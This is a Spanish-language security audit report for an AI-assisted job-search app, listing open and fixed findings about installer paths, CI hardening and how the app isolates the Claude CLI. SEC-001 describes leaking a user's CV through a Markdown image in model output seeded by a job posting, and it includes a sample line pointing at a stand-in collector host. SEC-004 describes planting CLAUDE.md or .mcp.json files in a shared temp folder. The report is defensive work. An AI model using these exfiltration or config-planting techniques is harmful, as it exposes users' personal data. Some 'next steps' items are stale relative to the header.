# Hallazgos de seguridad: Lazarus

Última corrida R6 · app 0.15.0 (build local) · 2026-12-08 · Gate: PENDIENTE DE VERIFICACIÓN · Cobertura: Full (con brechas)

|            | Critical | High | Medium | Low | Info |
|---|---|---|---|---|---|
| Abiertos | 0 | 0 | 0 | 1 | 2 |
| Corregidos, a verificar | 0 | 0 | 4 | 4 | 0 |
| Riesgos aceptados | 0 | 0 | 0 | 0 | 0 |

Delta vs R5 (app 0.15.0): se corrigieron **SEC-007** (canonical_url solo acepta http/https), **SEC-005** (CI con actions por SHA, `permissions: contents: read`, `persist-credentials: false`) y **SEC-006** parcial (verificación SHA-256 del runtime en build.sh + topes de versión en requirements; el lockfile con hashes de dependencias queda pendiente). Abierto solo SEC-004 (Low) y SEC-008/009 (Info).

Delta vs R4 (app 0.14.0): el setup del asistente de IA se movió a un **asistente de primera ejecución dentro de la app** (muestra el estado de Claude/Codex/Ollama, deja elegir e instala/conecta), y el instalador volvió a ser **silencioso**. Como la instalación del CLI corre con el usuario (no elevada), **SEC-011 se cierra de nuevo** y sale de riesgos aceptados. SEC-001/SEC-002 siguen a verificar; SEC-003 verificado en parte. (Aparte, arreglo funcional no-seguridad: `codex exec` ahora detecta flags por versión, por el error `unexpected argument '-a'`.)

Delta vs R2: se corrigieron SEC-001 (filtro `safe_md` global), SEC-003 (rutas completas) y SEC-002 (aislamiento MCP de `claude -p`).

## Abiertos

### SEC-004 · Low · Carpeta de trabajo de Claude predecible y compartida en Linux (/tmp/lazarus-claude), sin verificar su dueño
- **Dónde:** lazarus/claude_client.py (workdir)
- **Categoría:** A02:2025 · CWE-377 · Confianza: Needs check
- **Qué está mal:** `Path(tempfile.gettempdir()) / "lazarus-claude"` se usa como cwd de `claude -p`. En Linux multiusuario otro usuario puede crearla antes con `.claude/settings.json`, `CLAUDE.md` o `.mcp.json`. No afecta Windows/macOS. (Mitigado en parte por SEC-002 en cuanto a MCP, pero hooks/CLAUDE.md siguen.)
- **Cómo corregirlo:** `~/.lazarus/claude-work` con permisos 700 y chequeo de dueño.
- **Visto por primera vez:** R1


## Abiertos (Info)

### SEC-008 · Info · La interfaz web local no tiene autenticación
- **Dónde:** .streamlit/config.toml (127.0.0.1, sin login)
- **Categoría:** A07:2025 · CWE-306 · Confianza: Confirmed
- **Cómo corregirlo:** Documentarlo; opcional, token aleatorio en la URL del lanzador.
- **Visto por primera vez:** R1

### SEC-009 · Info · El modo debug guarda en disco los prompts completos, incluido el texto del CV
- **Dónde:** lazarus/runlog.py (Run.debug_dump); apagado por defecto
- **Categoría:** A09:2025 · CWE-532 · Confianza: Confirmed
- **Cómo corregirlo:** Advertir en Configuración y borrar `logs/debug` al desactivar.
- **Visto por primera vez:** R1 · **Cumplimiento:** Datos personales (CV)

## Corregidos, a verificar

### SEC-007 · Low · [Corregido en 0.15.0] Las URL de vacantes se limitan a http/https
- **Qué cambió:** `normalize.canonical_url` devuelve "" para cualquier esquema que no sea http/https (`javascript:`, `data:`, `mailto:`, `ftp:`…), así no llega a un enlace clickeable. Cubierto por `tests/test_security.py::test_canonical_url_*`.
- **Visto por primera vez:** R1 · **Corregido:** R6

### SEC-005 · Low · [Corregido en 0.15.0] CI endurecido
- **Qué cambió:** `.github/workflows/tests.yml` fija las actions por SHA completo (checkout@v4.2.2, setup-python@v5.3.0), agrega `permissions: contents: read` y `persist-credentials: false`.
- **Visto por primera vez:** R1 · **Corregido:** R6

### SEC-006 · Low · [Corregido parcial en 0.15.0] Integridad del build
- **Qué cambió:** `installer/build.sh` verifica el SHA-256 del runtime embebido antes de empaquetar (`PY_SHA256`), y `requirements*.txt` ahora tienen topes de versión (`<major`) para evitar saltos no revisados. **Pendiente:** lockfile con hashes de todas las dependencias (`pip-compile --generate-hashes`), a correr en el entorno de build.
- **Visto por primera vez:** R1 · **Corregido:** R6 (parcial)


### SEC-001 · Medium · [Corregido en 0.12.0] Salida del asistente renderizada sin filtrar (exfiltración del CV por imagen remota)
- **Qué cambió:** Nuevo `safe_md()` en lazarus/ui.py que neutraliza la sintaxis de imágenes Markdown, aplicado como **punto de control único** vía `harden_markdown()`: parchea `st.markdown/info/success/warning/error/caption/write` al importar la UI, así ningún sink de salida del modelo queda sin filtrar (ni los futuros). El HTML crudo ya no se renderiza (no se usa `unsafe_allow_html` con texto del modelo; `chips()` escapa corchetes).
- **A verificar:** Que una vacante con `![x](http://host/colector?d=...)` en su descripción no dispare una petición saliente al abrir Preparar entrevista / Vacantes / CV a medida / Tutor. Cubierto por pruebas unitarias (`tests/test_security.py::test_safe_md_*`) y humo de todas las vistas.
- **Visto por primera vez:** R1 · **Corregido:** R3

### SEC-003 · Medium · [Corregido en 0.12.0, verificado en parte en 0.13.0] Instalador: rutas completas para powershell/where/taskkill/cmd
- **Qué cambió:** `installer/lazarus.nsi` usa `"$SYSDIR\WindowsPowerShell\v1.0\powershell.exe"`, `"$SYSDIR\where.exe"`, `"$env:SystemRoot\System32\taskkill.exe"` y `"$SYSDIR\cmd.exe"`. El primer ejecutable de cada llamada tiene ruta completa; ya no hay nombres pelados en contexto elevado. (En 0.13.0 volvió `cmd.exe` para lanzar npm, pero con ruta completa.)
- **A verificar / verificado:** El instalador 0.13.0 corrió completo en Windows (detección, cierre de procesos, extracción, instalación) sin fallar por rutas. Falta un caso borde: equipo sin `tar.exe` (usa la rama Expand-Archive).
- **Visto por primera vez:** R1 · **Corregido:** R3

### SEC-002 · Medium · [Corregido en 0.12.0] `claude -p` se aísla de la configuración MCP del usuario
- **Qué cambió:** `claude_client.command()` agrega `--strict-mcp-config --mcp-config '{"mcpServers":{}}'` cuando la versión instalada lo soporta (detectado una vez con `claude --help`, cacheado). Con eso Claude ignora los servidores MCP del usuario al procesar texto de terceros. La lista negra de herramientas (`--disallowedTools`) sigue en toda versión.
- **A verificar:** Con una versión de Claude Code que soporte el flag, confirmar que un `.mcp.json` del usuario no se carga durante una llamada de Lazarus. Pendiente evaluar aislar también hooks/`CLAUDE.md`/settings (`--setting-sources`), no incluido por incertidumbre de versión.
- **Visto por primera vez:** R1 · **Corregido:** R3

### SEC-011 · Medium · [Corregido en 0.14.0] La instalación del CLI corre con el usuario, no elevada
- **Qué cambió:** El setup del asistente se movió del instalador al **asistente de primera ejecución de la app**. `Lazarus.install_cli()` corre `npm install -g <paquete>` con el usuario (sin elevación), así que los scripts de ciclo de vida de los paquetes ya no corren como administrador. El instalador quedó silencioso y no ejecuta npm. (En 0.13.0 esto fue un riesgo aceptado al instalar desde el .exe elevado; 0.14.0 lo revierte.)
- **A verificar:** En Windows, que el wizard instale el CLI elegido y la app lo detecte; y que el instalador no ejecute npm.
- **Visto por primera vez:** R2 · **Corregido:** R3 (revertido en R4, recorregido en R5)

### SEC-010 · Low · [Corregido en 0.11.0, verificado por código en R3] El cierre del instalador ya no termina procesos ajenos por nombre
- **Qué cambió:** Macro `STOP_LAZARUS` filtra por `ExecutablePath -like "$INSTDIR\python\*"` o `CommandLine -like "*$INSTDIR*"`, no por regex `streamlit`/`lazarus`.
- **A verificar:** Comportamiento en un equipo real con un segundo proyecto homónimo fuera de `$INSTDIR`.
- **Visto por primera vez:** R1 · **Corregido:** R2

## Verificado y limpio (evidencia de cobertura)

- **`install_cli` corre sin elevación:** las pruebas confirman que el comando es exactamente `npm install -g <pkg>` sin `sudo`/`runas` (`tests/test_security.py`).
- **Inyección en la URL de GitHub (`import_github_skills`):** usuario validado con regex estricta antes de interpolar; parámetros por `params=`. Sin SSRF ni path traversal.
- **SSRF en Ollama:** el host viene de la config del usuario, no de texto de terceros; Ollama no expone herramientas.
- **Inyección SQL:** consultas parametrizadas; nombres de tabla en `delete_cv` son literales del código.
- **XSS por HTML crudo:** `unsafe_allow_html=True` solo con CSS/estructura estática o texto escapado con `html.escape`; `chips()` escapa corchetes.

## Riesgos aceptados
_Ninguno._

## Falsos positivos
_Ninguno nuevo._

## Descartes de triage (para revisión humana) — sin cambios desde R1
- bandit:B608 / sqlalchemy-execute-raw-query · consultas parametrizadas.
- bandit:B324 / insecure-hash-sha1 · SHA-1 como huella de deduplicación, no control de seguridad.
- bandit:B314 / use-defused-xml · `xml.etree` sin entidades externas.
- bandit:B310 / dynamic-urllib · URL fija de health local.
- bandit:B603/B404/B607/B606 / dangerous-subprocess · argumentos en lista, sin shell.
- semgrep:detect-generic-ai · inventario de uso de IA; cubierto por SEC-001/SEC-002.
- detect-secrets · clave ficticia de prueba / caché local.

## Cobertura y límites
- **Sin git en este entorno:** auditoría sobre el árbol de la build 0.12.0; conviene re-correr sobre el commit publicado.
- **Verificación dinámica pendiente:** los cuatro arreglos (SEC-001/002/003/011) y SEC-007/SEC-010 requieren un equipo Windows/Streamlit en vivo. El gate queda PENDIENTE hasta esa verificación.
- **No se corrieron escáneres externos** (zizmor/semgrep/bandit/pip-audit) en R3; SEC-005/SEC-006 se arrastran de R1.

## Do this first (lo que queda)
1. **Verificar en Windows lo que falta:** SEC-001 (que una vacante con imagen Markdown no dispare una petición saliente) y SEC-002 (que un `.mcp.json` del usuario no se cargue). El setup del instalador (detección/elección/instalación) ya se verificó en el camino Claude; falta el camino Codex (npm --prefix) y el equipo sin `tar.exe`.
2. **SEC-007** — limitar esquemas de URL a http/https al guardar. Cambio chico, cierra el último XSS plausible.
3. **SEC-005 / SEC-006** — fijar actions por SHA y lockfile con hashes. Endurece la cadena de suministro del build.

→ Recommended next: `/securitymaxxing:redteam` para probar con un PoC que SEC-001 ya no exfiltra; luego `/securitymaxxing:harden` para SEC-005/006 y `/securitymaxxing:ship-check` antes de distribuir el .exe.
